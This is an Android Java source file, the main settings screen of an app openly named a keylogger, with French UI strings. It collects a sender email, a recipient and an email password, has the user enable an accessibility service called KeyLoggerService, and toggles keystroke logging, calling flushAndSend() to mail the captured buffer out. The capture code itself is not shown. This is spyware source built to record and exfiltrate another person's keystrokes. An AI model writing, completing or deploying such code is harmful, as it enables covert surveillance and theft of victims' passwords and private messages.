package com.klsservices.keylogger;

import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.provider.Settings;
import android.text.TextUtils;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.widget.Button;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;

import androidx.appcompat.app.AppCompatActivity;

import java.util.List;

public class MainActivity extends AppCompatActivity {

    private EditText etEmailFrom, etEmailTo, etPassword;
    private Button btnSave, btnOpenAccessibility, btnToggleLogging;
    private TextView tvStatus;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        etEmailFrom = findViewById(R.id.et_email_from);
        etEmailTo = findViewById(R.id.et_email_to);
        etPassword = findViewById(R.id.et_password);
        btnSave = findViewById(R.id.btn_save);
        btnOpenAccessibility = findViewById(R.id.btn_accessibility);
        btnToggleLogging = findViewById(R.id.btn_toggle_logging);
        tvStatus = findViewById(R.id.tv_status);

        loadSettings();

        btnSave.setOnClickListener(v -> saveSettings());
        btnOpenAccessibility.setOnClickListener(v -> openAccessibilitySettings());
        btnToggleLogging.setOnClickListener(v -> toggleLogging());
    }

    @Override
    protected void onResume() {
        super.onResume();
        updateStatus();
    }

    private void loadSettings() {
        android.content.SharedPreferences prefs = getSharedPreferences("kl_settings", MODE_PRIVATE);
        etEmailFrom.setText(prefs.getString("email_from", ""));
        etEmailTo.setText(prefs.getString("email_to", ""));
        etPassword.setText(prefs.getString("email_password", ""));
    }

    private void saveSettings() {
        String from = etEmailFrom.getText().toString().trim();
        String to = etEmailTo.getText().toString().trim();
        String password = etPassword.getText().toString().trim();

        if (TextUtils.isEmpty(from) || TextUtils.isEmpty(to) || TextUtils.isEmpty(password)) {
            Toast.makeText(this, "Remplissez tous les champs", Toast.LENGTH_SHORT).show();
            return;
        }

        android.content.SharedPreferences prefs = getSharedPreferences("kl_settings", MODE_PRIVATE);
        prefs.edit()
                .putString("email_from", from)
                .putString("email_to", to)
                .putString("email_password", password)
                .apply();

        Toast.makeText(this, "Paramètres sauvegardés ✓", Toast.LENGTH_SHORT).show();
    }

    private void openAccessibilitySettings() {
        startActivity(new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS));
    }

    private void toggleLogging() {
        if (KeyLoggerService.getInstance() == null) {
            Toast.makeText(this, "Service d'accessibilité non démarré", Toast.LENGTH_SHORT).show();
            return;
        }

        if (KeyLoggerService.loggingEnabled) {
            // Désactive le logging et flush le buffer restant
            KeyLoggerService.loggingEnabled = false;
            KeyLoggerService.getInstance().flushAndSend();
            Toast.makeText(this, "KeyLogger ARRÊTÉ — plus aucun enregistrement", Toast.LENGTH_LONG).show();
        } else {
            KeyLoggerService.loggingEnabled = true;
            Toast.makeText(this, "KeyLogger REPRIS — enregistrement actif", Toast.LENGTH_LONG).show();
        }
        updateStatus();
    }

    private void updateStatus() {
        android.view.accessibility.AccessibilityManager am = 
            (android.view.accessibility.AccessibilityManager) getSystemService(Context.ACCESSIBILITY_SERVICE);
        boolean isAccessibilityEnabled = false;

        List<AccessibilityServiceInfo> enabledServices = 
            am.getEnabledAccessibilityServiceList(
                AccessibilityServiceInfo.FEEDBACK_GENERIC);

        for (AccessibilityServiceInfo service : enabledServices) {
            if (service.getResolveInfo() != null && 
                service.getResolveInfo().serviceInfo != null &&
                service.getResolveInfo().serviceInfo.packageName 
                    .equals("com.klsservices.keylogger")) {
                isAccessibilityEnabled = true;
                break;
            }
        }

        if (!isAccessibilityEnabled) {
            tvStatus.setText("❌ Keylogger INACTIF - Activez le service d'accessibilité");
            btnToggleLogging.setText("⏸ Arrêter le KeyLogger");
        } else if (!KeyLoggerService.loggingEnabled) {
            tvStatus.setText("⏸ Keylogger EN PAUSE (service actif, logging désactivé)");
            btnToggleLogging.setText("▶ Reprendre le KeyLogger");
        } else {
            tvStatus.setText("✅ Keylogger ACTIF");
            btnToggleLogging.setText("⏸ Arrêter le KeyLogger");
        }
    }
}